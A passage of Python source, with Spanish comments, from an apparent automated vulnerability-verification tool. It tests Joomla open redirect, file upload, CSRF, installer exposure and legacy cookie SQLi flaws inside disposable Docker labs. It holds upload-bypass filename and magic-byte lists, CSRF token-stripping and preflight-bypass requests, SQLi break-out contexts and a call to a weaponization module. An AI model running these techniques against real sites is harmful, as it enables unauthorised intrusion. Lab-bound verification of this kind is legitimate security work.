            "metodo": m, "endpoint": endpoint, "intentos": tried,
        })

        if tried:
            first_e = tried[0]
            first_body = f"status={first_e.get('status')} location={first_e.get('location','')}"
            _add_shot(boot, boot.base_url + endpoint, m, first_e.get("status", 0) or 0, first_body,
                      "Petición de control — open redirect (respuesta base)")
        if confirmed_entry:
            res.verified = True
            res.ok = True
            res.evidence["status_code_respuesta"] = confirmed_entry["status"]
            res.evidence["location_recibida"] = confirmed_entry["location"]
            res.evidence["url_externa_ganadora"] = confirmed_entry["target"]
            res.detail = (f"OPEN REDIRECT confirmado: la peticion con {redirect_param}="
                          f"{confirmed_entry['target']!r} produjo un {confirmed_entry['status']} "
                          f"con Location={confirmed_entry['location']!r}")
            step("VERIFICADO: Location contiene el dominio externo enviado.")
            _add_shot(boot, boot.base_url + endpoint, m, confirmed_entry["status"],
                      f"Location: {confirmed_entry['location']}",
                      f"VERIFICADO — open redirect a {evil_host}", highlight=evil_host)
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de bypass para {redirect_param} y "
                          f"ninguna produjo un redirect con '{evil_host}' en Location")
            if tried:
                first = tried[0]
                res.evidence["respuesta_cuerpo_recorte"] = (
                    f"status={first.get('status')} location={first.get('location')!r}")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_joomla_file_upload(
    ext_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, file_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Octava clase de Joomla: equivalente a verify_drupal_file_upload/
    verify_wordpress_file_upload. Busca el fichero subido en TODO el webroot (ver
    find_in_webroot en _Lab) en vez de una unica carpeta fija -- a diferencia de Drupal (siempre
    sites/default/files para 'public://'), Joomla no tiene un unico destino para cualquier
    subida: el media manager por defecto usa 'images/' (opcion global de com_media), pero una
    extension vulnerable puede escribir en su propia carpeta bajo media/<slug>/ o en cualquier
    otra ruta del webroot -- se asume esto ultimo y se busca ancho en vez de estrecho. El resto
    de la logica (magic bytes, doble extension, aritmetica ejecutada) es igual que en
    Drupal/WordPress. Nota (supuesto NO verificado en vivo en este desarrollo, a diferencia del
    resto de la prueba): no se confirmo si la imagen oficial 'joomla:5-apache' trae, dentro de
    images/, un .htaccess que niegue ejecucion de PHP como el que Drupal SI trae por defecto en
    sites/*/files -- si no lo trae, un .php subido ahi se ejecutaria sin necesitar ninguna
    configuracion debil adicional del Apache objetivo; si lo trae, aplican las mismas variantes
    de bypass que para Drupal. Se deja la bateria completa en cualquier caso porque el rigor de
    la prueba (verified SOLO si el PHP se ejecuta de verdad) no depende de esa suposicion."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(ext_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    file_param = file_param_hint or _pick_param(parameters, _FILE_UPLOAD_HINTS)
    if not file_param:
        res.detail = "no se identifico el parametro (campo de formulario) del fichero subido"
        res.limitations.append("la verificacion de file-upload necesita saber que campo lleva el "
                               "fichero; afina 'parameters' en la hipotesis del LLM o pasalo a "
                               "mano (file_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_joomla_lab(lab, ext_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        m = (http_method or "POST").upper()
        variants = [
            ("binoracle_{t}.php", b"", "image/jpeg"), ("binoracle_{t}.php.jpg", b"", "image/jpeg"),
            ("binoracle_{t}.phtml", b"", "image/jpeg"), ("binoracle_{t}.php5", b"", "image/jpeg"),
            ("binoracle_{t}.php7", b"", "image/jpeg"), ("binoracle_{t}.php3", b"", "image/jpeg"),
            ("binoracle_{t}.pht", b"", "image/jpeg"), ("binoracle_{t}.phar", b"", "application/octet-stream"),
            ("binoracle_{t}.pHp", b"", "image/jpeg"), ("binoracle_{t}.jpg.php", b"", "image/jpeg"),
            ("binoracle_{t}.php;.jpg", b"", "image/jpeg"),
            ("binoracle_{t}.jpg", b"GIF89a;", "image/gif"),
            ("binoracle_{t}.jpg", b"\xff\xd8\xff\xe0", "image/jpeg"),
            ("binoracle_{t}.png", b"\x89PNG\r\n\x1a\n", "image/png"),
        ]
        other_params = {k: v for k, v in (dict(parameters) if isinstance(parameters, dict)
                                          else dict.fromkeys(parameters or [], "")).items()
                        if k != file_param}
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "file_param": file_param, "metodo": m, "endpoint": endpoint,
        })

        found = False
        tried = []
        first_resp_captured = False
        for tmpl, magic, content_type in variants:
            token = _token()
            fname = tmpl.format(t=token)
            a, b = secrets.randbelow(8000) + 1000, secrets.randbelow(8000) + 1000
            expected = a + b
            php_payload = magic + f"<?php echo {a}+{b}; ?>".encode()
            step(f"subiendo '{fname}' con {file_param} (magic bytes={magic!r})...")
            try:
                resp = boot.sub_sess.request(
                    m, boot.base_url + endpoint, data=other_params,
                    files={file_param: (fname, php_payload, content_type)}, timeout=20)
            except Exception as e:
                tried.append({"filename": fname, "error_subida": str(e)})
                continue
            if not first_resp_captured:
                res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                first_resp_captured = True
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición subida de fichero — control", highlight="")
            found_path = lab.find_in_webroot(token)
            entry = {"filename": fname, "status_subida": resp.status_code,
                    "encontrado_en_contenedor": found_path}
            if not found_path:
                tried.append(entry)
                continue
            rel = found_path.replace("/var/www/html", "", 1)
            candidate_url = boot.base_url + rel
            entry["url_publica"] = candidate_url
            step(f"'{fname}' se guardo en {found_path}; pidiendolo directo para ver si se EJECUTA...")
            try:
                # _http_request (no requests.get directo): misma razon que verify_joomla_exposure
                # mas abajo -- reintenta si el contenedor recien subido el fichero aun no responde
                # del todo, y enruta por Burp MCP si esta configurado, igual que el resto.
                r2 = _http_request("GET", candidate_url, timeout=15)
            except Exception as e:
                entry["error_peticion_directa"] = str(e)
                tried.append(entry)
                continue
            pattern = re.compile(rf"(?<!\d){expected}(?!\d)")
            executed = bool(pattern.search(r2.text or ""))
            entry["status_peticion_directa"] = r2.status_code
            entry["suma_esperada"] = expected
            entry["suma_presente"] = executed
            tried.append(entry)
            if executed:
                found = True
                res.evidence["filename_ganador"] = fname
                res.evidence["url_publica_ganadora"] = candidate_url
                res.evidence["status_code_respuesta"] = r2.status_code
                res.evidence["respuesta_cuerpo_recorte"] = (r2.text or "")[:500]
                step(f"VERIFICADO: {candidate_url} devolvio {expected} (={a}+{b}) -- el fichero "
                     f"subido se EJECUTA como PHP.")
                _add_shot(boot, candidate_url, "GET", r2.status_code, r2.text or "",
                          f"VERIFICADO — webshell ejecutada en {fname}, suma={expected}", highlight=str(expected))
                break
        res.evidence["intentos"] = tried
        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"FILE UPLOAD confirmado: '{res.evidence['filename_ganador']}' se "
                          f"subio via {file_param} y se EJECUTO como PHP al pedirlo en "
                          f"{res.evidence['url_publica_ganadora']}")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de nombre/extension/magic-bytes y "
                          f"ninguna produjo un fichero que se ejecutara como PHP -- el "
                          f"file-upload no se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_joomla_csrf(
    ext_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, email_param_hint: str = "", pass_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Novena clase de Joomla: equivalente a verify_drupal_csrf/verify_wordpress_csrf. Mismo
    self-CSRF (el admin ataca su propia cuenta), pero a diferencia de Drupal (uid=1 siempre) el
    admin de Joomla NO tiene un ID fijo -- se usa `boot.admin_id`, leido por SQL directo en
    _bootstrap_joomla_lab, nunca un "1" asumido. Se quita cualquier campo que luzca a token
    anti-CSRF Joomla (el hash hex de 32 caracteres cuyo NOMBRE, no el valor, varia por sesion --
    ver _joomla_login) ademas de nonce/token/csrf genericos -- si el endpoint real exige ese
    campo (parte del formulario Joomla estandar), esta peticion desnuda falla honestamente en vez
    de fingir un resultado."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(ext_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    email_p = email_param_hint or _pick_param(parameters, _EMAIL_HINTS)
    pass_p = pass_param_hint or _pick_param(parameters, _PASS_HINTS)
    if not (email_p or pass_p):
        res.detail = "no se identifico un parametro de email ni de password en la hipotesis"
        res.limitations.append("la verificacion de CSRF (self-targeting) necesita un parametro "
                               "de email o de password; afina 'parameters' en la hipotesis del "
                               "LLM o pasalos a mano")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_joomla_lab(lab, ext_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res
        if boot.admin_sess is None:
            res.detail = ("no se pudo autenticar como admin con su password original -- no se "
                          "puede simular el self-CSRF sin esa sesion")
            return res

        m = (http_method or "POST").upper()
        payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
        for k in list(payload.keys()):
            if (re.fullmatch(r"[a-f0-9]{32}", k) or
                    any(h in k.lower() for h in ("nonce", "token", "csrf"))):
                del payload[k]
        new_email = f"csrf-takeover-{_token()}@binoracle-lab.invalid" if email_p else None
        new_pass = secrets.token_urlsafe(10) + "A1!" if pass_p else None
        if email_p:
            payload[email_p] = new_email
        if pass_p:
            payload[pass_p] = new_pass
        id_p = _pick_param(parameters, _ID_HINTS)
        if id_p:
            payload[id_p] = boot.admin_id   # admin real -- leido por SQL, nunca asumido

        headers_base = {"Origin": "https://binoracle-csrf-lab.invalid",
                        "Referer": "https://binoracle-csrf-lab.invalid/evil-page.html"}
        res.evidence.update({
            "admin_user": boot.admin_user, "admin_password_original": boot.admin_pass,
            "admin_id": boot.admin_id, "payload_forjado": payload,
            "origin_ficticio": headers_base["Origin"], "metodo": m, "endpoint": endpoint,
        })

        def check_effect():
            if new_pass:
                sess = _joomla_login(boot.base_url, boot.admin_user, new_pass)
                return sess is not None
            if new_email:
                actual_email = lab.mysql_query(
                    f"SELECT email FROM joom_users WHERE id={boot.admin_id};")
                return actual_email == new_email
            return False

        import json as _json_mod
        delivery_attempts = [
            ("form-encoded (formulario real)", lambda: boot.admin_sess.request(
                m, boot.base_url + endpoint, data=payload if m != "GET" else None,
                params=payload if m == "GET" else None, headers=headers_base, timeout=20)),
            ("JSON (application/json)", lambda: boot.admin_sess.request(
                m, boot.base_url + endpoint, json=payload,
                headers={**headers_base, "Content-Type": "application/json"}, timeout=20)),
            ("JSON via text/plain (bypass de preflight)", lambda: boot.admin_sess.request(
                m, boot.base_url + endpoint, data=_json_mod.dumps(payload),
                headers={**headers_base, "Content-Type": "text/plain"}, timeout=20)),
        ]
        confirmed = False
        delivery_tried = []
        for label, send_fn in delivery_attempts:
            step(f"enviando la peticion forjada -- {label}, sesion del admin, SIN token, "
                 f"Origin/Referer externo ficticio...")
            try:
                resp = send_fn()
                status = resp.status_code
            except Exception as e:
                delivery_tried.append({"modo": label, "error": str(e)})
                continue
            if not boot.shots:
                _add_shot(boot, boot.base_url + endpoint, m, status,
                          resp.text if hasattr(resp, "text") else "",
                          f"petición CSRF forjada — {label}")
            ok_effect = check_effect()
            delivery_tried.append({"modo": label, "status": status, "efecto_confirmado": ok_effect})
            if ok_effect:
                confirmed = True
                res.evidence["modo_entrega_ganador"] = label
                res.evidence["status_code_respuesta"] = status
                _add_shot(boot, boot.base_url + endpoint, m, status,
                          "CSRF confirmado — efecto real tras peticion sin token",
                          f"VERIFICADO — CSRF ({label})")
                break
        res.evidence["intentos_entrega"] = delivery_tried
        if new_pass:
            res.evidence["segundo_login_password_nueva"] = confirmed
        elif new_email:
            res.evidence["email_esperado"] = new_email

        if confirmed:
            res.verified = True
            res.ok = True
            res.detail = (f"CSRF confirmado ({res.evidence['modo_entrega_ganador']}): una "
                          f"peticion SIN token, con Origin/Referer externo ficticio, usando la "
                          f"sesion YA autenticada del admin, cambio de verdad su propia cuenta")
            step(f"VERIFICADO: CSRF confirmado ({res.evidence['modo_entrega_ganador']}).")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(delivery_tried)} formas de entrega y en ninguna se "
                          f"confirmo el efecto -- el CSRF no se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_joomla_exposure(
    ext_source_dir: Optional[str], slug: Optional[str], endpoint: str,
    http_method: str, confirm_string: str = "", on_step=None, budget_s: float = 1200.0,
    parameters=None,
) -> "WpVerifyResult":
    """Equivalente Joomla de verify_drupal_exposure: verifica que un endpoint (p.ej.
    /installation/index.php) sigue ACCESIBLE en un Joomla YA instalado, cuando deberia
    auto-bloquearse tras la instalacion (CVEs tipicos: 'installer expuesto' permite
    re-configurar la BD, o un XSS reflejado en algun paso del wizard -- parameters+
    confirm_string para verificar el reflejo). Funciona con extensiones (ext_source_dir+slug) o
    solo con Joomla core (ambos None). DELIBERADAMENTE standalone -- igual que
    verify_drupal_exposure NO levanta un _DrupalLabSession completo, esta funcion tampoco levanta
    un _JoomlaLabSession (no hace falta usuario de bajo privilegio ni login para esta prueba,
    solo instalar y pedir el endpoint directamente)."""
    step = on_step or (lambda _m: None)
    res = WpVerifyResult()

    if not _docker_daemon_ok():
        res.available = False
        res.detail = "sin daemon Docker alcanzable"
        return res
    if not confirm_string:
        res.detail = "verify_joomla_exposure necesita confirm_string para confirmar el acceso"
        return res

    _has_ext = bool(ext_source_dir and slug and
                    os.path.isdir(os.path.join(ext_source_dir, slug)))

    lab = _Lab(_token())
    try:
        root_pw, db_pw = secrets.token_urlsafe(16), secrets.token_urlsafe(16)
        admin_user, admin_pass = "binoracleadmin", secrets.token_urlsafe(12) + "A1!"

        step("levantando laboratorio Joomla+MySQL aislado en Docker (red propia)...")
        lab.setup_network()
        lab.start_mysql(root_pw, db_pw)
        if not lab.mysql_ready(db_pw):
            res.detail = "MySQL no respondio a tiempo"
            res.logs.append("docker logs (mysql):\n" + lab.logs_tail(lab.mysql))
            return res

        step("MySQL listo; arrancando Joomla (instalacion desatendida oficial)...")
        port = lab.start_joomla(db_pw, admin_user, admin_pass, "admin@binoracle-lab.invalid",
                                "Binoracle Admin")
        if not port:
            res.detail = "no se pudo publicar el puerto de Joomla"
            res.logs.append("docker logs (joomla):\n" + lab.logs_tail(lab.joomla))
            return res
        if not lab.install_ready():
            res.detail = "la instalacion desatendida de Joomla no termino a tiempo"
            res.logs.append("docker logs (joomla):\n" + lab.logs_tail(lab.joomla))
            return res
        if not lab.http_ready(port):
            res.detail = "Joomla no respondio a tiempo"
            res.logs.append("docker logs (joomla):\n" + lab.logs_tail(lab.joomla))
            return res
        base_url = f"http://{_lab_host()}:{port}"
        step(f"Joomla listo e instalado en {base_url}...")

        if _has_ext:
            step(f"copiando la extension ({slug}) y activandola...")
            if not lab.install_extension(ext_source_dir, slug):
                res.detail = "no se pudo instalar la extension en el laboratorio"
                return res
            lab.mysql_query(f"UPDATE joom_extensions SET enabled=1 WHERE element='{slug}';")

        m = (http_method or "GET").upper()
        ep = endpoint or "/installation/index.php"
        url = base_url.rstrip("/") + ep
        _params_dict = parameters if isinstance(parameters, dict) else (
            dict.fromkeys(parameters or [], "") if parameters else {})
        step(f"probando acceso a {ep} en Joomla instalado (confirm_string={confirm_string!r})...")
        try:
            # _http_request (no requests.request directo): punto unico de entrada HTTP
            # compartido por TODOS los verificadores -- reintenta automaticamente si el
            # laboratorio Joomla+MySQL recien levantado aun no esta listo del todo (error
            # TCP transitorio a mitad de verificacion) y, si hay un Burp MCP configurado
            # (ver configure_burp_mcp en wpverify.py), enruta esta peticion por ahi igual
            # que el resto en vez de saltarselo con una llamada directa a requests.
            resp = _http_request(
                m, url, allow_redirects=True, timeout=20, verify=False,
                data=_params_dict if m != "GET" and _params_dict else None,
                params=_params_dict if m == "GET" and _params_dict else None)
            body = resp.text or ""
            step(f"respuesta: HTTP {resp.status_code}, {len(body)}B")
            _cs_lower = (confirm_string or "").lower()
            # Eco de peticion: si la pagina solo refleja la URL/params enviados, el
            # confirm_string no es evidencia de explotacion (mismo guard que genericverify).
            from .genericverify import _strip_payload_echo as _sp_echo_joomla
            _cmp = _sp_echo_joomla(body, confirm_string, url, _params_dict) if confirm_string else body
            _cs_in_body = _cs_lower in _cmp.lower()
            _body_escaped = _cmp.replace("&lt;", "<").replace("&gt;", ">").replace("&amp;", "&").replace("&#039;", "'").replace("&quot;", '"')
            _cs_unescaped = _cs_lower in _body_escaped.lower() and "&lt;" + _cs_lower[:3] not in _cmp.lower()
            _static_hit = None
            if (_cs_in_body or _cs_unescaped) and _params_dict:
                # Negative control: with attacker-supplied params, the confirm string must
                # not already be present on the bare endpoint (generic page text).
                from .genericverify import _confirm_string_in_baseline
                _static_hit = _confirm_string_in_baseline(
                    confirm_string, base_url, ep, method=m, target_url=url)
            if _static_hit:
                res.ok = True
                res.evidence["not_verified_reason"] = (
                    "confirm_string tambien aparece en la respuesta sin payload (baseline) -- "
                    "contenido generico de la pagina, no prueba de explotacion")
                res.detail = "LEAD (no confirmado): confirm_string presente tambien en baseline"
                res.evidence["body_excerpt"] = body[:300]
            elif _cs_in_body or _cs_unescaped:
                res.verified = True
                res.ok = True
                res.confidence = "confirmed"
                res.detail = (f"confirm_string {confirm_string!r} encontrado en {ep} "
                              f"(HTTP {resp.status_code}) — el instalador está accesible "
                              f"en un Joomla ya instalado")
                res.evidence.update({
                    "endpoint": ep, "http_status": resp.status_code,
                    "confirm_string": confirm_string, "body_excerpt": body[:500],
                })
            else:
                res.detail = (f"confirm_string {confirm_string!r} no encontrado en {ep} "
                              f"(HTTP {resp.status_code})")
                res.evidence["body_excerpt"] = body[:300]
        except Exception as e:
            # Exception generica (no solo requests.exceptions.RequestException): _http_request
            # puede enrutar por Burp MCP (BurpMCPError) en vez de requests directo -- ver arriba.
            res.detail = f"error HTTP al acceder a {ep}: {e}"
    finally:
        lab.teardown()
    return res


# ---------------------------------------------------------------------------------------------
# Tercera clase de Joomla: SQLi ciega via cookie en una extension LEGACY (pre-4.0) que Joomla 5
# no puede ni arrancar. Ver el docstring de verify_joomla_legacy_module_sqli_cookie() para el
# porque de todo este bloque -- nace de investigar CVE-2025-40636 (mod_vvisit_counter 2.0.4j3,
# INCIBE-2025-0540) de verdad contra el codigo fuente real descargado, no de teoria.
# ---------------------------------------------------------------------------------------------

_PHP_CLI_IMAGE = "php:8.3-cli"
_LEGACY_SQLI_SLEEP_SECONDS = 4.0
# A diferencia de los contextos de genericverify.py (pensados para WHERE col='$val'), un modulo
# Joomla legacy tipico envuelve el valor en funciones SQL anidadas (confirmado en vivo contra
# CVE-2025-40636: "WHERE ip=UNHEX(SHA1('$ip'))", DOS parentesis de cierre) -- de ahi las variantes
# con ')) y ))) que genericverify.py no trae.
_LEGACY_SQLI_CONTEXTS = ("", "'", "')", "'))", "')))", '"', '")', '"))', '")))')
_LEGACY_SQLI_COMMENTS = ("-- -", "#")

# Entorno Joomla minimo de pega -- NO es un parche, NO sanea nada. Su unico trabajo es poner de
# vuelta los NOMBRES de metodo de JFactory/JDatabaseDriver/JURI que el paquete `joomla/database`
# que usan Joomla 4 Y 5 borro (query(), Quote(), getErrorNum(), getErrorMsg() -- confirmado en
# vivo leyendo su propio DatabaseDriver.php: solo quedan execute()/quote()), para que el codigo
# real SIN MODIFICAR de la extension legacy pueda correr lo bastante para llegar a su propia
# construccion de SQL. Cada metodo o no hace nada (helpers de UI/documento) o le pasa la query a
# mysqli SIN escapar ni reescribir nada -- exactamente lo que hacia el JDatabaseMySQLi real de
# Joomla 3, para que la vulnerabilidad se ejecute tal cual viene en el fichero descargado.
_LEGACY_STUBS_PHP = r"""<?php
define('_JEXEC', 1);
define('DS', DIRECTORY_SEPARATOR);
define('JPATH_BASE', '/tmp');
define('JPATH_SITE', '/tmp');

function jimport($p) {}

class JParamsStub {
    public function get($key, $default = null) { return $default; }
}

class JUserStub {
    public $guest = true;
}

class JDocumentStub {
    public function addStyleSheet($x) {}
}

class JFactory {
    private static $db = null;
    public static function getDBO() {
        if (self::$db === null) { self::$db = new JDatabaseStub(); }
        return self::$db;
    }
    public static function getUser() { return new JUserStub(); }
    public static function getDocument() { return new JDocumentStub(); }
    public static function getLanguage() { return new JLanguageStub(); }
}

class JLanguageStub { public function getTag() { return 'en-GB'; } }

class JLanguage {
    public static function getInstance($tag) { return new JLanguageInstanceStub(); }
}
class JLanguageInstanceStub {
    public function load($ext) { return true; }
    public function hasKey($string) { return false; }
    public function _($string, $interpretBackSlashes = true) { return $string; }
}
class JLanguageHelper {
    public static function detectLanguage() { return 'en-GB'; }
}

class JError {
    public static function raiseWarning($code, $msg) {
        fwrite(STDERR, "JError::raiseWarning($code): $msg\n");
    }
}

class JURI {
    public static function base($pathOnly = false) { return '/'; }
}

class JFile {
    public static function exists($p) { return false; }
    public static function read($p) { return ''; }
}

class JBrowser {
    public static function getInstance() { return new JBrowserStub(); }
}
class JBrowserStub {
    public function isRobot() { return false; }
}

/**
 * Re-implementacion fiel (solo los NOMBRES) del JDatabaseMySQLi legacy, contra una conexion
 * mysqli real a un MySQL real desechable. setQuery()/query()/loadRow()/loadResult()/
 * loadObject() no tocan, escapan ni reescriben el SQL en ningun momento -- se lo pasan a
 * mysqli_query() tal cual, igual que el driver real de Joomla 3 contra el que se escribio esta
 * extension.
 */
class JDatabaseStub {
    private $conn;
    private $sql = '';
    private $lastErrNo = 0;
    private $lastErrMsg = '';

    public function __construct() {
        $host = getenv('MVC_DB_HOST') ?: '127.0.0.1';
        $user = getenv('MVC_DB_USER') ?: 'root';
        $pass = getenv('MVC_DB_PASS') ?: '';
        $name = getenv('MVC_DB_NAME') ?: 'legacysqli';
        $this->conn = mysqli_connect($host, $user, $pass, $name);
        if (!$this->conn) {
            fwrite(STDERR, "mysqli_connect failed: " . mysqli_connect_error() . "\n");
            exit(1);
        }
    }

    public function setQuery($sql) {
        // Joomla sustituye el placeholder de prefijo '#__' en tiempo de query
        // (DatabaseDriver::replacePrefix) -- la MISMA sustitucion, nada mas.
        $prefix = getenv('MVC_DB_PREFIX') ?: 'jos_';
        $this->sql = str_replace('#__', $prefix, $sql);
        return $this;
    }

    public function query() {
        $res = @mysqli_query($this->conn, $this->sql);
        if ($res === false) {
            $this->lastErrNo = mysqli_errno($this->conn);
            $this->lastErrMsg = mysqli_error($this->conn);
        } else {
            $this->lastErrNo = 0; $this->lastErrMsg = '';
        }
        return $res;
    }

    public function loadRow() {
        $res = @mysqli_query($this->conn, $this->sql);
        if ($res === false) {
            $this->lastErrNo = mysqli_errno($this->conn);
            $this->lastErrMsg = mysqli_error($this->conn);
            return array();
        }
        $this->lastErrNo = 0; $this->lastErrMsg = '';
        $row = mysqli_fetch_row($res);
        return $row === null ? array() : $row;
    }

    public function loadResult() {
        $row = $this->loadRow();
        return isset($row[0]) ? $row[0] : null;
    }

    public function loadObject() {
        $res = @mysqli_query($this->conn, $this->sql);
        if ($res === false) {
            $this->lastErrNo = mysqli_errno($this->conn);
            $this->lastErrMsg = mysqli_error($this->conn);
            return null;
        }
        $this->lastErrNo = 0; $this->lastErrMsg = '';
        $obj = mysqli_fetch_object($res);
        return $obj === null ? null : $obj;
    }

    public function getErrorNum() { return $this->lastErrNo; }
    public function getErrorMsg() { return $this->lastErrMsg; }
    public function getAffectedRows() { return mysqli_affected_rows($this->conn); }
    public function Quote($text, $escape = true) {
        return "'" . ($escape ? mysqli_real_escape_string($this->conn, $text) : $text) . "'";
    }
}
"""

# Arnes que de verdad instancia la clase real de la extension (sin tocar su fichero) y mide
# cuanto tarda su constructor -- el oraculo por tiempo. MVC_COOKIE_VALUE ausente (no seteada) =
# sin cookie en absoluto (usado para la ejecucion semilla); presente = se manda esa cookie.
_LEGACY_HARNESS_PHP = r"""<?php
// PHP 8.1+ hace que mysqli lance excepcion por defecto; el driver legacy real que esta
// extension espera simplemente devuelve false y deja que quien llama compruebe
// getErrorNum() -- se iguala ese comportamiento para que una query NO relacionada con la que
// de verdad se esta probando (p.ej. el INSERT posterior, con una forma de ruptura distinta a
// la del SELECT objetivo) no aborte el script antes de poder leer la senal de tiempo.
mysqli_report(MYSQLI_REPORT_OFF);

require __DIR__ . '/stubs.php';

$moduleDir = '/module';
$entryFile = getenv('MVC_ENTRY_FILE');
$className = getenv('MVC_CLASS_NAME');
$cookieName = getenv('MVC_COOKIE_NAME');
$cookieVal = getenv('MVC_COOKIE_VALUE');

if ($cookieName !== false && $cookieVal !== false && $cookieVal !== '') {
    $_COOKIE[$cookieName] = $cookieVal;
}
$_SERVER['REMOTE_ADDR'] = '203.0.113.7';
$_SERVER['HTTP_USER_AGENT'] = 'binoracle-harness/1.0';

require $moduleDir . '/' . $entryFile;

$params = new JParamsStub();

$t0 = microtime(true);
$obj = new $className($params);
$elapsed = microtime(true) - $t0;

fwrite(STDOUT, "ELAPSED_SECONDS=" . $elapsed . "\n");
"""


class _LegacySqlHarnessLab:
    """Recursos Docker efimeros (red + MySQL + PHP-CLI) para verify_joomla_legacy_module_sqli_cookie.
    Deliberadamente SIN contenedor Joomla -- ver el docstring de esa funcion para el porque."""

    def __init__(self, tag: str):
        self.tag = tag
        self.net = f"binoracle-legacysqli-{tag}"
        self.mysql = f"binoracle-legacysqli-{tag}-db"
        self.php = f"binoracle-legacysqli-{tag}-php"
        self.db_pw = ""
        self._created: List[tuple] = []
        self._last_run_error = ""   # stderr/stdout real del ultimo "docker run" fallido

    def sh(self, *args, timeout=60.0):
        # Bug real (mismo patron que genericverify.py/_GenericLab.sh): _run() es un
        # subprocess.run() crudo -- un build/exec colgado (TimeoutExpired) o el daemon Docker
        # cayendo a mitad de verificacion (OSError) se propagaba sin capturar hasta
        # investigate_cve(), perdiendo la investigacion ENTERA (incluidos hallazgos ya
        # confirmados por el LLM), no solo la verificacion dinamica.
        try:
            return _run(["docker"] + list(args), timeout=timeout)
        except subprocess.TimeoutExpired as e:
            return subprocess.CompletedProcess(
                args=["docker"] + list(args), returncode=124,
                stdout=(e.stdout or "") if isinstance(e.stdout, str) else "",
                stderr=f"docker {' '.join(args)} timed out after {timeout}s")
        except OSError as e:
            return subprocess.CompletedProcess(
                args=["docker"] + list(args), returncode=127,
                stdout="", stderr=f"docker binary unavailable or exec failed: {e}")

    def setup_network(self):
        _net_err = ""
        for _attempt in range(3):
            r = self.sh("network", "create", self.net, timeout=30)
            if r.returncode == 0:
                break
            _net_err = r.stderr.strip()[:200]
            if _attempt < 2:
                time.sleep(3)
        else:
            raise RuntimeError(f"docker network create failed: {_net_err}")
        self._created.append(("network", self.net))

    def start_mysql(self, db_pw: str) -> bool:
        # mismo bug/fix que _Lab.start_mysql arriba: comprobar el returncode evita agotar el
        # timeout completo de mysql_ready() cuando el "docker run" fallo de entrada.
        self.db_pw = db_pw
        r = self.sh("run", "-d", "--name", self.mysql, "--network", self.net, "--platform", "linux/amd64",
               "-e", f"MYSQL_ROOT_PASSWORD={db_pw}", "-e", "MYSQL_DATABASE=legacysqli",
               "-e", "MYSQL_USER=legacysqli", "-e", f"MYSQL_PASSWORD={db_pw}", _MYSQL_IMAGE,
               timeout=90)
        if r.returncode != 0:
            self._last_run_error = (r.stderr or r.stdout or "").strip()[:300]
            return False
        self._created.append(("container", self.mysql))
        return True

    def mysql_ready(self, tries: int = 100, delay: float = 3.0) -> bool:
        for _ in range(tries):
            r = self.sh("exec", self.mysql, "mysqladmin", "ping", "-ulegacysqli",
                       f"-p{self.db_pw}", "-h", "127.0.0.1", timeout=10)
            if r.returncode == 0:
                return True
            time.sleep(delay)
        return False

    def start_php(self) -> bool:
        r = self.sh("run", "-d", "--name", self.php, "--network", self.net, "--platform", "linux/amd64",
               _PHP_CLI_IMAGE, "sleep", "infinity", timeout=90)
        if r.returncode != 0:
            self._last_run_error = (r.stderr or r.stdout or "").strip()[:300]
            return False
        self._created.append(("container", self.php))
        return True

    def php_mysqli_ready(self, timeout: float = 90.0) -> bool:
        r = self.sh("exec", self.php, "sh", "-c",
